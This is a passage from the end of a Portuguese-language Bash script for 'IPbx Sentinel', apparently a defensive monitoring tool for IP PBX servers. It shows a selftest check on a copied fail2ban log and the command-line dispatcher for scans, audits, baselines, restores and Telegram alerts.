  if [ "$(grep -c -E 'Ban|Unban' "$T/etc-ipbx/f2b.out" 2>/dev/null)" = "2" ] && ! grep -q 'senha=' "$T/etc-ipbx/f2b.out" && ! grep -q 'Found' "$T/etc-ipbx/f2b.out"; then ok=$((ok+1)); else bad=$((bad+1)); echo "FALHA: copia do log do fail2ban"; fi
  rm -rf "$T"
  echo "Selftest: $ok ok, $bad falha(s)."; [ "$bad" -eq 0 ]
}

case "${1:-}" in
  --install)     shift; cmd_install "$@" ;;
  --set-cliente) set_cliente "$2" "$3" ;;
  --sudo-ok)
    [[ "$2" =~ ^[A-Za-z0-9_.-]{1,32}$ ]] || { echo "Uso: ipbx-sentinel --sudo-ok USUARIO"; exit 1; }
    set_conf SENTINEL_SUDO_OK "$(printf '%s\n%s\n' "${SENTINEL_SUDO_OK//,/$'\n'}" "$2" | sed '/^$/d' | sort -u | paste -sd, -)"
    echo "Ok: sudo sem senha liberado para o usuario $2 (os demais continuam alertando)." ;;
  --notify)      send_telegram "$2" ;;
  --uninstall)   rm -f /etc/cron.d/ipbx-sentinel; echo "Cron do Sentinel removido." ;;
  --list)        cmd_list ;;
  --restore)     cmd_restore "$2" ;;
  --baseline)    mkdir -p "$STATE_DIR"; rm -f "$STATE_DIR/identity.baseline"; identity_check; echo "Foto de contas/senhas refeita ($(wc -l < "$STATE_DIR/identity.baseline" 2>/dev/null || echo 0) itens)." ;;
  --selftest)    cmd_selftest ;;
  --test-alert)  send_telegram "Teste do IPbx Sentinel"$'\n'"Se esta mensagem chegou, o alerta esta funcionando e identifica o cliente acima." ; echo "Enviado (se o Telegram estiver configurado)." ;;
  --incremental) do_scan inc ;;
  --host)        host_checks ;;
  --digest)      cmd_digest ;;
  --status)      identity_status ;;
  --audit)       cmd_audit "$2" "$3" ;;
  --update-framework) cmd_update_framework ;;
  --alert-restored) send_telegram "ALERTA: IPBX SENTINEL APAGADO E RESTAURADO"$'\n'"O Sentinel (ou seu agendamento) foi apagado e restaurado automaticamente. Investigue quem tem acesso root." ;;
  --scan|"")     do_scan full ;;
  *) echo "Uso: $0 [--scan|--incremental|--host|--status|--audit [DIAS] [full]|--update-framework|--install|--uninstall|--list|--restore ARQ|--digest|--baseline|--test-alert|--selftest]"; exit 1 ;;
esac
exit 0
